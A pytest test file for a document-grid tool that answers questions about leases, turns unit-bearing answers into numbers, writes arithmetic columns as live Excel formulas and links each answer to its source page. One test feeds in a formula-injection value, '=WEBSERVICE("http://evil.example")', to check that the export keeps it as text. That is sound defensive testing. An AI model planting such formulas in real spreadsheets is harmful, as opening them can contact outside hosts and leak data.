"""A column of the document grid can build on another, a column of figures can be summed, and every answer leads to its page (31 Dec 2026:
answers were text and no link opened a file).

Doors: grid.grid(...) with a question that names another column in square brackets, or one that begins with "=", and grid.to_excel(...)."""
import re
import shutil

import pytest
from openpyxl import load_workbook

import build_desk as D
from engines.forge.common import find_soffice
from engines.research import grid as G
from engines.research import library as R

LEASE = "The monthly rent of these premises is {rent} and it is paid in advance on the first day of each month to the landlord. " * 2
NOTICE = "Either party may end this lease with a notice period of {days} days, given in writing to the address on the first page. " * 2
RENT, SPAN, LONGER = "Monthly rent", "Notice period", "Is [Notice period] longer than 75 days?"


class Clerk(D.Reader):
    def __init__(self):
        super().__init__({})

    def chat(self, *, messages, **kw):
        said = str(messages[-1]["content"])
        days = re.search(r"notice period of (\d+) days", said)
        rent = re.search(r"premises is (\S+ \S+) and", said)
        n = days and days[1]
        self.book = {"longer than 75": (f"{n} days", "Yes" if n and int(n) > 75 else "No", f"{n} days") if n else ("no such words", "", ""),
                     SPAN: (f"{n} days", f"{n} days", f"notice period of {n} days") if n else ("no such words", "", ""),
                     RENT: (rent[1], rent[1], rent[1]) if rent else ("no such words", "", "")}
        return super().chat(messages=messages, **kw)


def _made(tmp_path, files: dict, questions, name="grid.xlsx"):
    """files: {file name: [paragraphs]}. The grid, its corpus, the clerk and the workbook, which stands beside the files."""
    c, rows = R.Corpus(str(tmp_path / ".store"), now="2026-12-31"), {}
    (tmp_path / "files").mkdir(exist_ok=True)
    for n, text in files.items():
        p = tmp_path / "files" / n
        D.pdf(p, text) if n.endswith(".pdf") else D.word(p, *text)
        rows[n] = [D.whole(c, p).id]
    clerk = Clerk()
    g = G.grid(c, rows, questions, client=clerk, model="stand-in", workers=1)
    return g, c, clerk, G.to_excel(g, c, str(tmp_path / name))


TWO = {"Maadi.pdf": [LEASE.format(rent="EGP 12,000"), NOTICE.format(days=60)], "Zamalek.pdf": [LEASE.format(rent="EGP 31,500"), NOTICE.format(days=90)]}


# ------------------------------------------------------------------------------------ a column that builds on a column
@pytest.mark.parametrize("order", [[SPAN, LONGER], [LONGER, SPAN]], ids=["after it", "before it"])
def test_a_column_that_names_another_is_answered_from_it(order, tmp_path):
    g, _, clerk, _ = _made(tmp_path, TWO, order)
    j = order.index(LONGER)
    assert [g.get(i, j).answer for i in (0, 1)] == ["No", "Yes"]
    for days in ("60 days", "90 days"):
        first = next(k for k, a in enumerate(clerk.asked) if days in a and "longer than 75" not in a)
        mine = next(k for k, a in enumerate(clerk.asked) if days in a and "longer than 75" in a)
        assert first < mine


def test_the_question_carries_the_answer_of_the_other_column(tmp_path):
    """The passages of the other column alone don't do: what was found there stands beside the question."""
    _, _, clerk, _ = _made(tmp_path, {"Zamalek.pdf": TWO["Zamalek.pdf"]}, [SPAN, LONGER])
    asked = next(a for a in clerk.asked if "longer than 75" in a)
    assert "90 days" in asked.replace("notice period of 90 days", ""), asked


def test_without_the_other_answer_no_call_is_made_and_the_cell_says_so(tmp_path):
    g, _, clerk, _ = _made(tmp_path, {"Giza.docx": [LEASE.format(rent="EGP 9,000")]}, [SPAN, LONGER])
    cell = g.get(0, 1)
    assert not cell.ok and SPAN in cell.answer + cell.note, cell
    assert not any("longer than 75" in a for a in clerk.asked)


def test_a_circle_is_refused_in_a_sentence(tmp_path, monkeypatch):
    """A circle needs columns with a name shorter than their question: the words before a colon are the column's name."""
    D.word(tmp_path / "a.docx", LEASE.format(rent="EGP 9,000"))
    seen = D.stand_in(monkeypatch, D.Reader({}))
    text, bad = D.office("document_grid", tmp_path, files=["a.docx"], questions=["Rent: monthly rent, or [Term]", "Term: length in months, or [Rent]"])
    assert bad and "Rent" in text and "Term" in text and len(text) < 300, text
    assert seen.asked == []


# ----------------------------------------------------------------------------------------------- figures are figures
def _column(ws, text):
    head = D.find(ws, text)
    return head, [ws.cell(r, head.column) for r in range(head.row + 1, head.row + 3)]


def test_answers_in_one_unit_are_numbers_and_the_unit_is_in_the_heading(tmp_path):
    *_, path = _made(tmp_path, TWO, [RENT, SPAN])
    ws = load_workbook(path).worksheets[0]
    head, got = _column(ws, RENT)
    assert [c.value for c in got] == [12000, 31500] and "EGP" in head.value, [head.value, *(c.value for c in got)]
    head, got = _column(ws, SPAN)
    assert [c.value for c in got] == [60, 90] and "days" in head.value


@pytest.mark.skipif(not find_soffice(), reason="LibreOffice not installed")
def test_a_column_of_arithmetic_is_a_live_formula(tmp_path):
    _, _, clerk, path = _made(tmp_path, TWO, [RENT, "=[Monthly rent]*12"])
    assert not any("*12" in a for a in clerk.asked)
    ws = load_workbook(path).worksheets[0]
    live = [c for row in ws.iter_rows() for c in row if c.data_type == "f" and "HYPERLINK" not in str(c.value)]
    assert len(live) == 2 and all("*12" in c.value for c in live), [c.value for c in live]
    assert [D.worked(path)[ws.title][c.coordinate].value for c in live] == [144000, 378000]


def test_mixed_units_stay_text(tmp_path):
    files = dict(TWO, **{"Zamalek.pdf": [LEASE.format(rent="USD 1,500"), NOTICE.format(days=90)]})
    *_, path = _made(tmp_path, files, [RENT])
    head, got = _column(load_workbook(path).worksheets[0], RENT)
    assert all(isinstance(c.value, str) for c in got) and "EGP" in got[0].value and "USD" in got[1].value and head.value.strip() == RENT


@pytest.mark.parametrize("answer, value, unit", [("EGP 12,000", 12000, "EGP"), ("60 days", 60, "days"), ("7.5%", 0.075, "%"), ("٧٫٥٪", 0.075, "%"), ("USD 1.25 million", 1.25, "USD million"),
                                                 ("١٢٬٥٠٠ جنيه", 12500, "جنيه"), ("-3.2%", -0.032, "%"), ("14.10", 14.10, "")])
def test_what_is_a_figure(answer, value, unit):
    got = G._figure(answer)
    assert got and got[0] == pytest.approx(value) and got[2] == unit, got


@pytest.mark.parametrize("answer", ["31 December 2027", "At least 60 days", "60 to 90 days", "12/2027", "0100123", "ISO-9001", "Yes", "60 days after the landlord's notice", "12,34,5", "Clause 14(b)", "3rd floor"])
def test_what_is_no_figure_stays_text(answer):
    assert G._figure(answer) is None


def test_an_answer_that_starts_with_an_equals_sign_stays_text(tmp_path):
    c = R.Corpus(str(tmp_path), now="2026-12-31")
    D.word(tmp_path / "a.docx", LEASE.format(rent="EGP 9,000"))
    s = c.add_file(tmp_path / "a.docx")
    g = G.Grid(["a"], ["Monthly rent"])
    g.cells[(0, 0)] = G.Cell('=WEBSERVICE("http://evil.example")', [f"{s.id}.p1"], True)
    ws = load_workbook(G.to_excel(g, c, str(tmp_path / "g.xlsx"))).worksheets[0]
    assert not [x for row in ws.iter_rows() for x in row if x.data_type == "f"]


# ------------------------------------------------------------------------------------ two clicks from answer to page
@pytest.mark.parametrize("names", [("Maadi.pdf", "Zamalek.pdf"), ("Lease of Maadi (signed) #2.pdf", "عقد الزمالك.pdf")], ids=["plain names", "spaces and Arabic"])
def test_an_answer_leads_to_its_source_and_the_source_to_the_file(names, tmp_path):
    home = tmp_path / "work"
    home.mkdir()
    long = " ".join(D.FILLER.format(n=k) for k in range(4))
    *_, path = _made(home, {names[0]: [long, long, LEASE.format(rent="EGP 12,000")], names[1]: [LEASE.format(rent="EGP 31,500")]}, [RENT])
    moved = tmp_path / "sent to a friend"
    shutil.move(str(home), str(moved))
    path = moved / "grid.xlsx"
    wb = load_workbook(path)
    for cell, name, page in zip(_column(wb.worksheets[0], RENT)[1], names, (3, 1)):
        sheet, _, at = D.leads_to(cell).rpartition("!")
        assert sheet == "Sources", (cell.value, D.leads_to(cell))
        row = wb["Sources"][re.search(r"\d+", at)[0]]
        said = " | ".join(str(c.value) for c in row if c.value is not None)
        assert name in said and ("2026-12-31" in said or "31 Dec" in said), said
        assert re.search(rf"(?<!\d){page}(?!\d)", said) and "EGP" in said, said
        behind = [D.file_behind(D.leads_to(c), path) for c in row]
        assert any(p and p.is_file() and p.name == name for p in behind), [D.leads_to(c) for c in row]


def test_an_answer_from_a_workbook_leads_to_its_cell(tmp_path):
    from openpyxl import Workbook
    wb = Workbook()
    wb.active.title = "Rent roll"
    for row in [["Shop", "Rent"], ["Maadi", 12500], ["Giza", 9750.5]]:
        wb.active.append(row)
    wb.save(tmp_path / "rents.xlsx")
    c = R.Corpus(str(tmp_path / ".store"), now="2026-12-31")
    s = c.add_file(tmp_path / "rents.xlsx", whole=True, own=True)
    g = G.grid(c, {"rents.xlsx": [s.id]}, ["Rent of Giza"], client=D.Reader({"Rent of Giza": ("9750.5", "9,750.5", "Giza | 9750.5")}), model="stand-in")
    row = load_workbook(G.to_excel(g, c, str(tmp_path / "g.xlsx")))["Sources"][2]
    assert row[2].value == "Rent roll!B3" and row[1].hyperlink.location == "'Rent roll'!B3" and row[1].hyperlink.target == "rents.xlsx"
